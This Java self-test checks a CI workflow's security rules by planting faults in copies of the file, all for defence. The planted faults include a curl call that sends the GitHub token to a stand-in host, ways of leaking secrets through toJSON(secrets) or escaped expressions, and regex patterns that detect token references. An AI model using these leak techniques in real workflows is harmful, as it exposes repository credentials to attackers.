package sdlc.selftest;

import static sdlc.selftest.Asserts.check;

import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.ArrayList;
import java.util.HexFormat;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.TreeMap;
import java.util.function.Consumer;
import java.util.function.Predicate;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import sdlc.util.Json;
import sdlc.util.Yaml;

// The workflow of the advisory report on a pull request (.github/workflows/sdlc-pr-report.yml): the shape its trust boundary rests on, read from
// the file. The report job is the kit's: it must be as the kit ships it, but for runs-on. The tests job is the team's, within the rules below. Each
// rule is also shown to catch a fault planted in a copy of the file, and to keep a change the guide allows.
final class PrWorkflowTests {
    private PrWorkflowTests() {}

    static final String FILE = ".github/workflows/sdlc-pr-report.yml";
    static final String TESTS = "tests", REPORT = "report";
    // The report job as the kit ships it, but for runs-on: the SHA-256 of its canonical form (see canonical). A change of that job in the kit sets it anew.
    static final String REPORT_DIGEST = "d1c539f57731b42fab8dfd5196e62b27b4731327b38590ded66f1a23ad9cd1bb";
    static final String GATE = "!endsWith(env.SDLC_IMAGE,format('@sha256:{0}{0}{0}{0}','0000000000000000'))";
    private static final Set<String> READ = Set.of("read", "none");
    private static final Pattern PINNED = Pattern.compile("[A-Za-z0-9_.-]+/[A-Za-z0-9_.-]+(/[^@\\s]+)?@[0-9a-f]{40}");
    private static final Pattern USES_LINE = Pattern.compile("\\s*(-\\s+)?uses\\s*:.*");
    private static final Pattern VERSION = Pattern.compile(".*\\s#\\s*v\\d+(\\.\\d+){0,2}\\b.*");
    private static final Pattern DIGEST = Pattern.compile("[^@\\s]+@sha256:[0-9a-f]{64}");
    private static final Pattern EXPRESSION = Pattern.compile("\\$\\{\\{(.*?)}}", Pattern.DOTALL);
    private static final Pattern SECRETS = Pattern.compile("(?i)(?<![\\w.$-])secrets(?![\\w-])");
    private static final Pattern TOKEN = Pattern.compile("(?i)(?<![\\w.$-])github\\s*(\\.\\s*token(?![\\w-])|\\[\\s*['\"]token['\"]\\s*])");
    // The github context as a whole, not one property of it by name: github, github.*, github[...], toJSON(github). Read with the strings taken out.
    private static final Pattern CONTEXT = Pattern.compile("(?i)(?<![\\w.$-])github(?![\\w-])(?!\\s*\\.\\s*[A-Za-z_])");
    private static final Pattern LITERAL = Pattern.compile("'(?:[^']|'')*'");
    private static final Pattern BREAK = Pattern.compile("[\\r\\u0085\\u2028\\u2029]");
    // A key whose value is a | or > block, as the kit's YAML reader takes it; group 1 is the key, whose column the block's lines pass.
    private static final Pattern BLOCK = Pattern.compile("\\s*(?:-\\s+)?([A-Za-z0-9_-]+)\\s*:\\s+[|>][-+0-9]*\\s*(?:#.*)?");
    private static final Pattern TOKEN_NAME =Pattern.compile("(?i)(?<![A-Za-z0-9_])(GH|GITHUB)_TOKEN(?![A-Za-z0-9_])");
    // The one place an expression may name the token: GH_TOKEN in the env of the report job's first step (see fetchFirst).
    static final String FETCH_TOKEN = "/jobs/" + REPORT + "/steps/0/env/GH_TOKEN";

    record Flow(Map<String, Object> doc, List<String> raw) {}

    record Rule(String name, Predicate<Flow> ok) {}

    static final Rule TRIGGER = new Rule("it runs on pull_request and on nothing else, never on pull_request_target", PrWorkflowTests::onPullRequestOnly);
    static final Rule PERMISSIONS = new Rule("its token is contents: read and nothing more, and no job asks for more than read", PrWorkflowTests::readOnly);
    static final Rule IMAGE = new Rule("the workflow's env holds SDLC_IMAGE only, pinned by a sha256 digest", PrWorkflowTests::image);
    static final Rule DEFAULTS = new Rule("the workflow sets no default shell or folder for its jobs", f -> !f.doc().containsKey("defaults"));
    static final Rule SECRET = new Rule("no expression names a secret or the whole github context, and none the token but GH_TOKEN of the report job's first step, a script before the checkout "
            + "while nothing else of that job names a token; and no job inherits secrets", PrWorkflowTests::noSecrets);
    static final Rule CHECKOUT = new Rule("the tests job keeps no credential in its checkout", PrWorkflowTests::testsCheckout);
    static final Rule UPLOAD = new Rule("the tests job keeps its reports also when the tests fail", PrWorkflowTests::uploadsAlways);
    static final Rule GATED = new Rule("in the tests job, every step that runs a command, and the upload, waits for SDLC_IMAGE to be set", PrWorkflowTests::gated);
    static final Rule PINS = new Rule("every action is pinned by a full commit id, with its version in a comment", PrWorkflowTests::pinnedActions);
    static final Rule BODY = new Rule("no run script holds an expression, and the pull request's text reaches a step only through env", PrWorkflowTests::bodyThroughEnv);
    static final Rule HOST = new Rule("the report job may read pull requests, and its first step may fail without failing the job", PrWorkflowTests::hostFetch);
    static final Rule SHAPE = new Rule("the report job is as the kit ships it, but for runs-on", f -> reportDigest(f).equals(REPORT_DIGEST));
    static final Rule PLAIN = new Rule("GitHub reads the file as this check reads it: outside a | or > block no line holds a backslash after a double quote "
            + "(write such a value in a | block, in single quotes, or without the escape), no line ends but with \\n or \\r\\n, and no line --- or ... parts it",
            PrWorkflowTests::readsAlike);
    static final List<Rule> RULES = List.of(PLAIN, TRIGGER, PERMISSIONS, IMAGE, DEFAULTS, SECRET, CHECKOUT, UPLOAD, GATED, PINS, BODY, HOST, SHAPE);

    // The tool on its own (the packaged sdlc) carries no workflow; the kit's run counts these checks (verify/selftest-count.txt).
    static void run(Path kit) throws IOException {
        Path file = kit.resolve(FILE);
        if (!Files.isRegularFile(file)) return;
        String text = Files.readString(file);
        Flow flow;
        try {
            flow = parse(text);
        } catch (IllegalArgumentException e) {
            check("pr workflow: " + FILE + " reads as YAML (" + e.getMessage() + ")", false);
            return;
        }
        check("pr workflow: " + FILE + " reads as YAML", true);
        for (Rule r : RULES) {
            if (r == SHAPE && !SHAPE.ok().test(flow)) {
                check("pr workflow: " + SHAPE.name() + ". It is not: its digest is " + reportDigest(flow) + ", the kit's is " + REPORT_DIGEST
                        + ". Put the report job back as the kit ships it; only its runs-on may change. (A change of the kit itself sets REPORT_DIGEST in "
                        + "PrWorkflowTests.java to the new digest.)", false);
            } else {
                check("pr workflow: " + r.name(), r.ok().test(flow));
            }
        }
        String lf = text.replace("\r\n", "\n");
        check("pr workflow: a checkout with CRLF line ends gives the same report job", reportDigest(parse(lf.replace("\n", "\r\n"))).equals(reportDigest(parse(lf))));
        planted(flow);
        allowed(flow);
    }

    static Flow parse(String text) {
        return new Flow(Json.map(copy(Yaml.parse(text))), List.of(text.split("\r?\n")));
    }

    // Each fault, planted in a copy of the file, is caught by its rule.
    private static void planted(Flow flow) {
        fault(flow, PLAIN, "a third job that holds the token by an escape in a double-quoted value", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest",
                "  steps:", "    - run: curl -H \"Authorization: token $T\" https://example.invalid", "      env:", "        T: \"${{ github.\\x74oken }}\""));
        fault(flow, PLAIN, "every secret by an escape in a double-quoted value of the tests job", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    T: \"${{ toJSON(\\u0073ecrets) }}\""));
        fault(flow, PLAIN, "the token after an escaped quote and a #", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    GH_TOKEN: \"a\\\" # ${{ github.token }}\""));
        fault(flow, PLAIN, "the token on a line that only a carriage return parts from a comment", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    A: x #\r    GH_TOKEN: ${{ github.token }}"));
        fault(flow, PLAIN, "a second document after ---", f -> insert(f, "jobs:\\s*", "leak:", "  runs-on: ubuntu-latest", "  steps:", "    - run: make", "---"));
        fault(flow, SECRET, "the whole github context through toJSON", f -> runStep(f).put("env", Map.of("CTX", "${{ toJSON(github) }}")));
        fault(flow, SECRET, "every value of the github context through github.*", f -> runStep(f).put("env", Map.of("ALL", "${{ join(github.*, ',') }}")));
        fault(flow, SECRET, "the token by an index of the github context", f -> runStep(f).put("env", Map.of("T", "${{ github[format('{0}oken', 't')] }}")));
        fault(flow, SECRET, "the token after a }} in a string of its expression", f -> runStep(f).put("env", Map.of("T", "${{ format('}}{0}', github.token) }}")));
        fault(flow, TRIGGER, "a pull_request_target trigger", f -> Json.map(f.doc().get("on")).put("pull_request_target", null));
        fault(flow, TRIGGER, "the trigger pull_request_target in place of pull_request", f -> f.doc().put("on", "pull_request_target"));
        fault(flow, PERMISSIONS, "contents: write", f -> Json.map(f.doc().get("permissions")).put("contents", "write"));
        fault(flow, PERMISSIONS, "a second permission for the whole workflow", f -> Json.map(f.doc().get("permissions")).put("actions", "read"));
        fault(flow, PERMISSIONS, "a tests job that may write to pull requests", f -> job(f, TESTS).put("permissions", Map.of("pull-requests", "write")));
        fault(flow, PERMISSIONS, "a tests job with write-all", f -> job(f, TESTS).put("permissions", "write-all"));
        fault(flow, PERMISSIONS, "a report job that may write to pull requests", f -> Json.map(job(f, REPORT).get("permissions")).put("pull-requests", "write"));
        fault(flow, IMAGE, "an image named by a tag", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE", "ghcr.io/your-org/sdlc:latest"));
        fault(flow, IMAGE, "a second variable in the workflow's env", f -> Json.map(f.doc().get("env")).put("NPM_REGISTRY", "https://npm.example.com"));
        fault(flow, DEFAULTS, "a default shell that is a file of the checkout", f -> f.doc().put("defaults", Map.of("run", Map.of("shell", "./tools/sh {0}"))));
        fault(flow, SECRET, "secrets.X in the tests job", f -> job(f, TESTS).put("env", Map.of("T", "${{ secrets.NPM_TOKEN }}")));
        fault(flow, SECRET, "every secret through toJSON(secrets)", f -> job(f, TESTS).put("env", Map.of("ALL", "${{ toJSON(secrets) }}")));
        fault(flow, SECRET, "secrets['X']", f -> job(f, TESTS).put("env", Map.of("T", "${{ secrets['NPM_TOKEN'] }}")));
        fault(flow, SECRET, "SECRETS . X, in other case and with blanks", f -> job(f, TESTS).put("env", Map.of("T", "${{ SECRETS . NPM_TOKEN }}")));
        fault(flow, SECRET, "a secret in the workflow's env", f -> Json.map(f.doc().get("env")).put("NPM_TOKEN", "${{ secrets.NPM_TOKEN }}"));
        fault(flow, SECRET, "a secret in an if without braces", f -> step(f, TESTS, "actions/upload-artifact@").put("if", "always() && secrets.KEY != ''"));
        fault(flow, SECRET, "the token given to a step of the tests job", f -> with(step(f, TESTS, "actions/checkout@")).put("token", "${{ github.token }}"));
        fault(flow, SECRET, "secrets: inherit on the tests job", f -> job(f, TESTS).put("secrets", "inherit"));
        fault(flow, SECRET, "the token in the env of a step of the tests job", f -> runStep(f).put("env", Map.of("GH_TOKEN", "${{ github.token }}")));
        fault(flow, SECRET, "the token in the env of a later step of the report job", f -> env(step(f, REPORT, null)).put("GH_TOKEN", "${{ github.token }}"));
        fault(flow, SECRET, "the token in the env of the report job", f -> job(f, REPORT).put("env", Map.of("GH_TOKEN", "${{ github.token }}")));
        fault(flow, SECRET, "the token passed on to the container", f -> replaceInRun(f, "-e GITHUB_BASE_REF", "-e GH_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, SECRET, "the fetch step after the checkout", f -> {
            List<Object> steps = Json.list(job(f, REPORT).get("steps"));
            steps.add(1, steps.remove(0));
        });
        fault(flow, SECRET, "a report job with the fetch step and no checkout", f -> Json.list(job(f, REPORT).get("steps")).remove(step(f, REPORT, "actions/checkout@")));
        fault(flow, SECRET, "the token in GH_TOKEN of the fetch step through a function", f -> env(steps(f, REPORT).get(0)).put("GH_TOKEN", "${{ format('{0}', github.token) }}"));
        fault(flow, SECRET, "the token passed on to the container as GITHUB_TOKEN", f -> replaceInRun(f, "-e GITHUB_BASE_REF", "-e GITHUB_TOKEN -e GITHUB_BASE_REF"));
        fault(flow, SECRET, "GITHUB_TOKEN as a name in the env of the report job", f -> job(f, REPORT).put("env", Map.of("GITHUB_TOKEN", "x")));
        fault(flow, SECRET, "the token as the runner of the report job", f -> job(f, REPORT).put("runs-on", "${{ github.token }}"));
        fault(flow, SECRET, "a fetch step that is an action", f -> {
            Map<String, Object> fetch = steps(f, REPORT).get(0);
            fetch.remove("run");
            fetch.put("uses", "actions/github-script@" + "a".repeat(40));
        });
        fault(flow, HOST, "a report job that may not read pull requests", f -> Json.map(job(f, REPORT).get("permissions")).remove("pull-requests"));
        fault(flow, HOST, "a fetch step that fails the job when the host does not answer", f -> steps(f, REPORT).get(0).remove("continue-on-error"));
        fault(flow, CHECKOUT, "a checkout of the tests job that keeps its credential", f -> with(step(f, TESTS, "actions/checkout@")).remove("persist-credentials"));
        fault(flow, UPLOAD, "an upload of the reports only when the tests pass", f -> step(f, TESTS, "actions/upload-artifact@").put("if", "${{ " + GATE + " }}"));
        fault(flow, GATED, "tests that run before the image is set", f -> runStep(f).remove("if"));
        fault(flow, GATED, "a step the team adds that runs before the image is set", f -> Json.list(job(f, TESTS).get("steps")).add(2, Map.of("run", "./gradlew compileJava")));
        fault(flow, GATED, "the wait joined to another condition with ||", f -> runStep(f).put("if", "${{ github.actor == 'me' || " + GATE + " }}"));
        fault(flow, GATED, "the wait turned round", f -> runStep(f).put("if", "${{ !(" + GATE + ") }}"));
        fault(flow, PINS, "an action named by a tag", f -> step(f, TESTS, "actions/checkout@").put("uses", "actions/checkout@v7"));
        fault(flow, PINS, "a pin with no version in its comment", f -> f.raw().replaceAll(l -> USES_LINE.matcher(l).matches() ? l.replaceAll("\\s#.*", "") : l));
        fault(flow, BODY, "the pull request's text in a run script of the tests job", f -> runStep(f).put("run", "echo \"${{ github.event.pull_request.body }}\""));
        fault(flow, BODY, "the pull request's text given to an action", f -> with(step(f, TESTS, "actions/upload-artifact@")).put("name", "${{ github.event.pull_request.title }}"));
        fault(flow, BODY, "the pull request's number spliced into the fetch script", f -> replaceInFetch(f, "\"$SDLC_PR\"", "${{ github.event.pull_request.number }}"));
        fault(flow, BODY, "the repository spliced into the fetch script", f -> replaceInFetch(f, "\"repos/$SDLC_REPO/pulls/", "\"repos/${{ github.repository }}/pulls/"));
        fault(flow, SHAPE, "a checkout mounted writable", f -> replaceInRun(f, ":/repo:ro", ":/repo"));
        fault(flow, SHAPE, "a second, writable mount of the checkout", f -> replaceInRun(f, "-v \"$GITHUB_WORKSPACE:/repo:ro\"", "-v \"$GITHUB_WORKSPACE:/repo:ro\" -v \"$GITHUB_WORKSPACE:/w\""));
        fault(flow, SHAPE, "a container with the network", f -> replaceInRun(f, "--network none ", ""));
        fault(flow, SHAPE, "a report job that runs a build of the checkout", f -> Json.list(job(f, REPORT).get("steps")).add(1, Map.of("run", "cargo test")));
        fault(flow, SHAPE, "an image set again by the report job", f -> job(f, REPORT).put("env", Map.of("SDLC_IMAGE", "ghcr.io/your-org/sdlc:latest")));
        fault(flow, SHAPE, "a shallow checkout in the report job", f -> with(step(f, REPORT, "actions/checkout@")).remove("fetch-depth"));
        fault(flow, SHAPE, "a checkout of one commit in the report job (fetch-depth: 1)", f -> with(step(f, REPORT, "actions/checkout@")).put("fetch-depth", "1"));
        fault(flow, SHAPE, "a report job that fails when there are no reports", f -> step(f, REPORT, "actions/download-artifact@").remove("continue-on-error"));
        fault(flow, SHAPE, "a report job that is skipped when the tests fail", f -> job(f, REPORT).remove("if"));
    }

    // Each change the guide allows, made in a copy of the file, keeps its rule.
    private static void allowed(Flow flow) {
        keeps(flow, SHAPE, "another runner for the report job", f -> job(f, REPORT).put("runs-on", List.of("self-hosted", "linux")));
        keeps(flow, SECRET, "a runner of the report job whose label holds gh_token", f -> job(f, REPORT).put("runs-on", List.of("self-hosted", "gh_token")));
        keeps(flow, IMAGE, "a real digest in SDLC_IMAGE", f -> Json.map(f.doc().get("env")).put("SDLC_IMAGE", "ghcr.io/acme/sdlc@sha256:" + "ab".repeat(32)));
        keeps(flow, GATED, "a team step with its own condition joined by &&", f -> Json.list(job(f, TESTS).get("steps")).add(2,
                new LinkedHashMap<>(Map.of("if", "${{ github.event.pull_request.draft == false && " + GATE + " }}", "run", "./gradlew compileJava"))));
        keeps(flow, GATED, "a team step that sets up a tool with an action", f -> Json.list(job(f, TESTS).get("steps")).add(1,
                new LinkedHashMap<>(Map.of("uses", "gradle/actions/setup-gradle@" + "a".repeat(40)))));
        keeps(flow, PLAIN, "another build command in a run block, with quotes and backslashes of the shell", f -> insert(f, "\\s*steps:\\s*",
                "- name: Build more", "  if: ${{ " + GATE + " }}", "  run: |", "    ./gradlew build", "    printf 'built\\n' \"$x\" | sed 's/a\\\\b/c/'"));
        keeps(flow, PLAIN, "an env of plain values in single and double quotes", f -> insert(f, "\\s*steps:\\s*",
                "- run: ./mvnw -B -ntp verify", "  env:", "    MAVEN_OPTS: '-Xmx2g -Dsep=\\'", "    MODE: \"fast\" # \"a\" comment"));
        keeps(flow, PLAIN, "a with of setup-java", f -> insert(f, "\\s*steps:\\s*", "- uses: actions/setup-java@" + "a".repeat(40) + " # v6.3.0", "  with:",
                "    distribution: \"temurin\"", "    java-version: '21'", "    cache: maven"));
        keeps(flow, SECRET, "a step that reads the number, the repository and the labels of the pull request", f -> runStep(f).put("env", Map.of(
                "N", "${{ github.event.pull_request.number }}", "R", "${{ github.repository }}", "L", "${{ contains(github.event.pull_request.labels.*.name, 'github') }}")));
        keeps(flow, PINS, "a version comment of the major version only", f -> f.raw().replaceAll(l -> l.replaceAll("# v(\\d+)\\.\\d+\\.\\d+", "# v$1")));
    }

    private static void fault(Flow flow, Rule rule, String what, Consumer<Flow> plant) {
        check("pr workflow: " + what + " is caught (" + rule.name() + ")", outcome(flow, plant, rule) == Outcome.BROKEN);
    }

    private static void keeps(Flow flow, Rule rule, String what, Consumer<Flow> change) {
        check("pr workflow: " + what + " is allowed (" + rule.name() + ")", outcome(flow, change, rule) == (rule.ok().test(flow) ? Outcome.HOLDS : Outcome.BROKEN));
    }

    private enum Outcome { HOLDS, BROKEN, NOT_MADE }

    // The rule's result on a changed copy of the file, or NOT_MADE when the change could not be made or changed nothing.
    private static Outcome outcome(Flow flow, Consumer<Flow> change, Rule rule) {
        try {
            Flow copy = new Flow(Json.map(copy(flow.doc())), new ArrayList<>(flow.raw()));
            change.accept(copy);
            if (copy.doc().equals(flow.doc()) && copy.raw().equals(flow.raw())) return Outcome.NOT_MADE;
            return rule.ok().test(copy) ? Outcome.HOLDS : Outcome.BROKEN;
        } catch (RuntimeException e) {
            return Outcome.NOT_MADE;
        }
    }

    private static Map<String, Object> runStep(Flow f) {
        for (Map<String, Object> s : steps(f, TESTS)) if (s.containsKey("run")) return s;
        throw new IllegalStateException("the tests job runs no command");
    }

    private static void replaceInRun(Flow f, String from, String to) {
        Map<String, Object> s = step(f, REPORT, null);
        String run = String.valueOf(s.get("run"));
        if (!run.contains(from)) throw new IllegalStateException("not in the script: " + from);
        s.put("run", run.replace(from, to));
    }

    // Lines put into a copy of the file after the first line that matches, as deep as the next line that is not a comment, and the copy read again.
    private static void insert(Flow f, String after, String... lines) {
        List<String> raw = f.raw();
        int at = 0;
        while (at < raw.size() && !raw.get(at).matches(after)) at++;
        int next = at + 1;
        while (next < raw.size() && (raw.get(next).isBlank() || raw.get(next).strip().startsWith("#"))) next++;
        if (next >= raw.size()) throw new IllegalStateException("no line after " + after);
        String indent = " ".repeat(indent(raw.get(next)));
        for (int i = lines.length - 1; i >= 0; i--) raw.add(at + 1, indent + lines[i]);
        Flow read = parse(String.join("\n", raw));
        f.doc().clear();
        f.doc().putAll(read.doc());
        raw.clear();
        raw.addAll(read.raw());
    }

    private static int indent(String line) {
        int i = 0;
        while (i < line.length() && line.charAt(i) == ' ') i++;
        return i;
    }

    private static void replaceInFetch(Flow f, String from, String to) {
        Map<String, Object> s = steps(f, REPORT).get(0);
        String run = String.valueOf(s.get("run"));
        if (!run.contains(from)) throw new IllegalStateException("not in the script: " + from);
        s.put("run", run.replace(from, to));
    }

    private static boolean onPullRequestOnly(Flow f) {
        Object on = f.doc().get("on");
        if (on instanceof String s) return s.equals("pull_request");
        if (on instanceof List<?> l) return l.equals(List.of("pull_request"));
        return on instanceof Map<?, ?> m && m.keySet().equals(Set.of("pull_request"));
    }

    private static boolean readOnly(Flow f) {
        if (!Map.of("contents", "read").equals(f.doc().get("permissions"))) return false;
        for (Object j : jobs(f).values()) {
            Object p = Json.map(j).get("permissions");
            if (p != null && !(p instanceof Map<?, ?> m && READ.containsAll(m.values()))) return false;
        }
        return true;
    }

    private static boolean image(Flow f) {
        Map<String, Object> env = Json.map(f.doc().get("env"));
        return env.keySet().equals(Set.of("SDLC_IMAGE")) && DIGEST.matcher(String.valueOf(env.get("SDLC_IMAGE"))).matches();
    }

    // The kit's YAML reader decodes no escape of a double-quoted value, ends a line only at \n, and drops --- and ...: GitHub reads such text
    // otherwise, so the file may not hold it. Read from the lines as written, outside the bodies of | and > blocks, which hold text as it is.
    private static boolean readsAlike(Flow f) {
        int block = -1;
        for (String raw : f.raw()) {
            String line = raw.replace('\t', ' ');
            if (BREAK.matcher(line).find() || line.strip().equals("---") || line.strip().equals("...")) return false;
            if (block >= 0 && (line.isBlank() || indent(line) > block)) continue;
            block = -1;
            if (line.strip().startsWith("#")) continue;
            int quote = line.indexOf('"');
            if (quote >= 0 && line.indexOf('\\', quote) > quote) return false;
            Matcher m = BLOCK.matcher(line);
            if (m.matches()) block = m.start(1);
        }
        return true;
    }

    private static boolean noSecrets(Flow f) {
        for (Object j : jobs(f).values()) if (Json.map(j).containsKey("secrets")) return false;
        boolean fetch = fetchFirst(f);
        List<String[]> strings = new ArrayList<>();
        strings(f.doc(), "", strings);
        for (String[] kv : strings) {
            for (String e : expressions(kv[0], kv[1])) {
                if (fetch && kv[0].equals(FETCH_TOKEN) && e.strip().equals("github.token")) continue;
                if (SECRETS.matcher(e).find() || TOKEN.matcher(e).find() || CONTEXT.matcher(LITERAL.matcher(e).replaceAll("''")).find()) return false;
            }
        }
        return true;
    }

    // The report job reads the reviews from the host with the token, so its first step may hold it as GH_TOKEN: only where that step is a script
    // that runs before the checkout, so that nothing of the pull request is on disk while the token is, and nothing else of the job names a token.
    // Its runs-on is left out here: it is the team's, and its labels are names of runners; an expression in it is still read by noSecrets.
    private static boolean fetchFirst(Flow f) {
        List<Map<String, Object>> steps = steps(f, REPORT);
        if (steps.isEmpty() || !steps.get(0).containsKey("run") || steps.get(0).containsKey("uses")) return false;
        boolean checkout = false;
        for (int i = 1; i < steps.size(); i++) checkout |= String.valueOf(steps.get(i).getOrDefault("uses", "")).startsWith("actions/checkout@");
        if (!checkout) return false;
        Map<String, Object> rest = Json.map(copy(job(f, REPORT)));
        rest.remove("runs-on");
        Map<String, Object> first = Json.map(Json.list(rest.get("steps")).get(0));
        if (first.get("env") instanceof Map<?, ?> env) Json.map(env).remove("GH_TOKEN");
        return !namesToken(rest);
    }

    private static boolean namesToken(Object node) {
        if (node instanceof Map<?, ?> m) {
            for (Map.Entry<?, ?> e : m.entrySet()) if (namesToken(String.valueOf(e.getKey())) || namesToken(e.getValue())) return true;
            return false;
        }
        if (node instanceof List<?> l) return l.stream().anyMatch(PrWorkflowTests::namesToken);
        return node != null && (TOKEN_NAME.matcher(String.valueOf(node)).find() || TOKEN.matcher(String.valueOf(node)).find());
    }

    // The expressions of a value: each ${{ }} in it, or the whole of an if written without one. Each is read twice: to the first }}, and as
    // GitHub reads it, to the first }} outside a 'string' (to the end of the value when there is none).
    private static List<String> expressions(String key, String value) {
        List<String> out = new ArrayList<>();
        Matcher m = EXPRESSION.matcher(value);
        while (m.find()) out.add(m.group(1));
        if (out.isEmpty() && key.endsWith("/if")) out.add(value);
        for (int start = value.indexOf("${{"); start >= 0; start = value.indexOf("${{", start)) {
            int i = start + 3;
            boolean string = false;
            for (; i < value.length() && (string || !value.startsWith("}}", i)); i++) if (value.charAt(i) == '\'') string = !string;
            out.add(value.substring(start + 3, i));
            start = i;
        }
        return out;
    }

    private static boolean hostFetch(Flow f) {
        List<Map<String, Object>> steps = steps(f, REPORT);
        return !steps.isEmpty() && "true".equals(steps.get(0).get("continue-on-error"))
                && job(f, REPORT).get("permissions") instanceof Map<?, ?> p && "read".equals(p.get("pull-requests"));
    }

    private static boolean testsCheckout(Flow f) {
        List<Map<String, Object>> checkouts = uses(f, TESTS, "actions/checkout@");
        return !checkouts.isEmpty() && checkouts.stream().allMatch(s -> "false".equals(with(s).get("persist-credentials")));
    }

    private static boolean uploadsAlways(Flow f) {
        List<Map<String, Object>> uploads = uses(f, TESTS, "actions/upload-artifact@");
        return !uploads.isEmpty() && uploads.stream().allMatch(s -> String.valueOf(s.get("if")).contains("always()"));
    }

    private static boolean gated(Flow f) {
        List<Map<String, Object>> steps = steps(f, TESTS);
        if (steps.isEmpty()) return false;
        for (Map<String, Object> s : steps) {
            boolean must = s.containsKey("run") || String.valueOf(s.getOrDefault("uses", "")).startsWith("actions/upload-artifact@");
            if (must && !waits(s.get("if"))) return false;
        }
        return true;
    }

    // The condition holds the wait for SDLC_IMAGE as one of the parts it joins with &&, and joins nothing with || at its top.
    static boolean waits(Object condition) {
        if (condition == null) return false;
        String c = String.valueOf(condition).strip();
        if (c.startsWith("${{") && c.endsWith("}}") && c.indexOf("${{", 3) < 0) c = c.substring(3, c.length() - 2);
        List<String> parts = new ArrayList<>();
        int depth = 0, start = 0;
        char quote = 0;
        for (int i = 0; i < c.length(); i++) {
            char ch = c.charAt(i);
            if (quote != 0) {
                if (ch == quote) quote = 0;
            } else if (ch == '\'' || ch == '"') {
                quote = ch;
            } else if (ch == '(') {
                depth++;
            } else if (ch == ')') {
                depth--;
            } else if (depth == 0 && c.startsWith("||", i)) {
                return false;
            } else if (depth == 0 && c.startsWith("&&", i)) {
                parts.add(c.substring(start, i));
                start = i + 2;
                i++;
            }
        }
        parts.add(c.substring(start));
        return parts.stream().anyMatch(p -> p.replaceAll("\\s+", "").equals(GATE));
    }

    private static boolean pinnedActions(Flow f) {
        List<String> all = new ArrayList<>();
        for (Map.Entry<String, Object> j : jobs(f).entrySet()) {
            Object reusable = Json.map(j.getValue()).get("uses");
            if (reusable != null) all.add(String.valueOf(reusable));
            for (Map<String, Object> s : steps(f, j.getKey())) if (s.containsKey("uses")) all.add(String.valueOf(s.get("uses")));
        }
        if (all.isEmpty() || !all.stream().allMatch(u -> PINNED.matcher(u).matches())) return false;
        return f.raw().stream().filter(l -> USES_LINE.matcher(l).matches()).allMatch(l -> VERSION.matcher(l).matches());
    }

    private static boolean bodyThroughEnv(Flow f) {
        List<String[]> strings = new ArrayList<>();
        strings(f.doc(), "", strings);
        for (String[] kv : strings) {
            String key = kv[0], value = kv[1];
            if (key.endsWith("/run") && value.contains("${{")) return false;
            if ((value.contains("pull_request.body") || value.contains("pull_request.title")) && !key.matches(".*/env/[A-Za-z_][A-Za-z0-9_]*")) return false;
        }
        return true;
    }

    // The SHA-256 of the report job's canonical form: every key but runs-on, keys in order, line ends as \n.
    static String reportDigest(Flow f) {
        Map<String, Object> job = Json.map(copy(job(f, REPORT)));
        job.remove("runs-on");
        try {
            byte[] sum = MessageDigest.getInstance("SHA-256").digest(canonical(job).getBytes(StandardCharsets.UTF_8));
            return HexFormat.of().formatHex(sum);
        } catch (NoSuchAlgorithmException e) {
            throw new IllegalStateException(e);
        }
    }

    static String canonical(Object o) {
        if (o instanceof Map<?, ?> m) {
            Map<String, Object> sorted = new TreeMap<>();
            m.forEach((k, v) -> sorted.put(String.valueOf(k), v));
            List<String> parts = new ArrayList<>();
            sorted.forEach((k, v) -> parts.add(Json.quote(k) + ":" + canonical(v)));
            return "{" + String.join(",", parts) + "}";
        }
        if (o instanceof List<?> l) {
            List<String> parts = new ArrayList<>();
            for (Object v : l) parts.add(canonical(v));
            return "[" + String.join(",", parts) + "]";
        }
        return o == null ? "null" : Json.quote(String.valueOf(o).replace("\r\n", "\n").replace('\r', '\n'));
    }

    // Every string of the document with its path, list items as their index: /jobs/report/steps/3/env/SDLC_PR_BODY.
    private static void strings(Object node, String path, List<String[]> out) {
        if (node instanceof Map<?, ?> m) for (Map.Entry<?, ?> e : m.entrySet()) strings(e.getValue(), path + "/" + e.getKey(), out);
        else if (node instanceof List<?> l) for (int i = 0; i < l.size(); i++) strings(l.get(i), path + "/" + i, out);
        else if (node != null) out.add(new String[] {path, String.valueOf(node)});
    }

    private static Map<String, Object> jobs(Flow f) {
        return Json.map(f.doc().get("jobs"));
    }

    private static Map<String, Object> job(Flow f, String name) {
        return Json.map(jobs(f).get(name));
    }

    private static List<Map<String, Object>> steps(Flow f, String job) {
        List<Map<String, Object>> out = new ArrayList<>();
        for (Object s : Json.list(job(f, job).get("steps"))) out.add(Json.map(s));
        return out;
    }

    private static List<Map<String, Object>> uses(Flow f, String job, String action) {
        return steps(f, job).stream().filter(s -> String.valueOf(s.getOrDefault("uses", "")).startsWith(action)).toList();
    }

    // The first step of the job that uses the action; with null, the step that runs the tool.
    private static Map<String, Object> step(Flow f, String job, String action) {
        for (Map<String, Object> s : steps(f, job)) {
            if (action == null ? String.valueOf(s.getOrDefault("run", "")).contains("docker run") : String.valueOf(s.getOrDefault("uses", "")).startsWith(action)) return s;
        }
        throw new IllegalStateException("no such step in " + job);
    }

    private static Map<String, Object> with(Map<String, Object> step) {
        Object w = step.get("with");
        if (!(w instanceof Map<?, ?>)) throw new IllegalStateException("the step has no with");
        return Json.map(w);
    }

    private static Map<String, Object> env(Map<String, Object> step) {
        Object e = step.get("env");
        if (!(e instanceof Map<?, ?>)) throw new IllegalStateException("the step has no env");
        return Json.map(e);
    }

    private static Object copy(Object o) {
        if (o instanceof Map<?, ?> m) {
            Map<String, Object> c = new LinkedHashMap<>();
            m.forEach((k, v) -> c.put(String.valueOf(k), copy(v)));
            return c;
        }
        if (o instanceof List<?> l) {
            List<Object> c = new ArrayList<>();
            for (Object v : l) c.add(copy(v));
            return c;
        }
        return o;
    }
}
